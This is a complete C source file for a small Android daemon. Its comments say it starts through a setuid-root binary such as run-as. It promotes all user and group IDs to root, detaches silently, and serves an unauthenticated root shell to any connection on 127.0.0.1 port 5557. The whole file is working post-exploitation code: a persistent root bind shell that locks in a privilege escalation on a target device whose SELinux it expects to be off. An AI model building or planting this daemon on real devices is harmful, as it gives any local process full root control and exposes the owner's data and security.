/* ssrv.c — root TCP shell daemon (aarch64, static musl).
 * Listens on 127.0.0.1:<port> (argv[1], default 5557). Every accepted
 * connection becomes a /system/bin/sh session running as root
 * (the process inherited euid 0 from the setuid run-as exec; SELinux
 * is expected to be disabled/permissive on the target device).
 *
 * Build: zig cc -target aarch64-linux-musl -static -O2 -o ssrv ssrv.c
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <grp.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#define DEFAULT_PORT 5557

static void daemonize(void) {
    pid_t pid = fork();
    if (pid < 0) _exit(1);
    if (pid > 0) _exit(0);          /* parent (the run-as invocation) returns */
    setsid();
    pid = fork();
    if (pid < 0) _exit(1);
    if (pid > 0) _exit(0);
    umask(0);
    chdir("/");
    close(0);
    close(1);
    close(2);
    int null = open("/dev/null", O_RDWR);
    if (null >= 0) { dup2(null, 0); dup2(null, 1); dup2(null, 2); if (null > 2) close(null); }
}

int main(int argc, char **argv) {
    int port = DEFAULT_PORT;
    if (argc > 1 && argv[1] && argv[1][0])
        port = atoi(argv[1]);
    if (port <= 0 || port > 65535) port = DEFAULT_PORT;

    /* The stub was exec'd through a setuid-root binary (run-as / SUID test),
     * so euid is 0 but the REAL uid/gid are still the caller's (e.g. 10123
     * on Android or nobody=65534).  Shells (mksh, BusyBox sh, bash, dash)
     * and SUID-aware applets detect ruid != euid and drop privileges back
     * to nobody.  Promote real/effective/saved IDs to root before forking
     * any shell so every child starts as a full uid=0 process. */
    setgroups(0, NULL);
    if (setgid(0) != 0 || setuid(0) != 0) _exit(6);

    daemonize();

    signal(SIGCHLD, SIG_IGN);
    int lfd = socket(AF_INET, SOCK_STREAM, 0);
    if (lfd < 0) _exit(2);
    int one = 1;
    setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK); /* 127.0.0.1 only */
    sa.sin_port = htons((unsigned short)port);
    if (bind(lfd, (struct sockaddr *)&sa, sizeof(sa)) < 0) _exit(3);
    if (listen(lfd, 32) < 0) _exit(4);

    for (;;) {
        struct sockaddr_in ca;
        socklen_t clen = sizeof(ca);
        int c = accept(lfd, (struct sockaddr *)&ca, &clen);
        if (c < 0) continue;
        pid_t p = fork();
        if (p < 0) { close(c); continue; }
        if (p == 0) {
            close(lfd);
            dup2(c, 0);
            dup2(c, 1);
            dup2(c, 2);
            if (c > 2) close(c);
            execl("/system/bin/sh", "sh", (char *)NULL);
            execl("/bin/sh", "sh", (char *)NULL);
            _exit(5);
        }
        close(c);
    }
}
